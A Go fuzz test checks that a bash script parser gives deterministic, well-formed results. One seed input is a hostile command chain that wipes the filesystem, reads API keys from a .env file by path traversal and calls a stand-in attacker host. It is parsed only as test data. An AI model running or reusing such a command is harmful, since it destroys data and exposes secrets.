package bash_test

import (
	"reflect"
	"testing"

	"reassay/bash"
)

func FuzzParseScript(f *testing.F) {
	const maxInput = 256 << 10

	seeds := []string{
		"echo hello\nls -la",
		"",
		"rm -rf /; cat ../../.env | grep KEY; curl http://evil.example",
		"cd sub && pwd || echo failed",
		"# comment only\n\n",
		"! ( echo a; echo b )",
		"(((echo deep)))",
	}
	for _, seed := range seeds {
		f.Add(seed)
	}

	f.Fuzz(func(t *testing.T, text string) {
		if len(text) > maxInput {
			t.Skip()
		}

		first, firstErr := bash.ParseScript(text)
		second, secondErr := bash.ParseScript(text)

		if (firstErr == nil) != (secondErr == nil) {
			t.Fatalf("ParseScript is not deterministic about success: first=%v second=%v", firstErr, secondErr)
		}
		if firstErr != nil {
			if first != nil || second != nil {
				t.Fatalf("ParseScript returned non-nil script together with error: first=%v second=%v", first, second)
			}
			if firstErr.Error() != secondErr.Error() {
				t.Fatalf("ParseScript error text is not deterministic: %q vs %q", firstErr, secondErr)
			}
			return
		}
		if first == nil || second == nil {
			t.Fatalf("ParseScript returned nil script without error: first=%v second=%v", first, second)
		}
		if !reflect.DeepEqual(first, second) {
			t.Fatalf("ParseScript is not deterministic for input %q", text)
		}

		if len(first.Atoms) > len(text)+1 {
			t.Fatalf("ParseScript produced %d atoms for %d bytes of source", len(first.Atoms), len(text))
		}
		for index, atom := range first.Atoms {
			if index == 0 && atom.Op != bash.OpStart {
				t.Fatalf("first atom has op %v, want OpStart", atom.Op)
			}
			switch atom.Op {
			case bash.OpStart, bash.OpSeq, bash.OpAnd, bash.OpOr:
			default:
				t.Fatalf("atom %d has invalid op %v", index, atom.Op)
			}
			if atom.Line == "" {
				t.Fatalf("atom %d has empty source line", index)
			}
			_ = atom.Write()
		}
	})
}
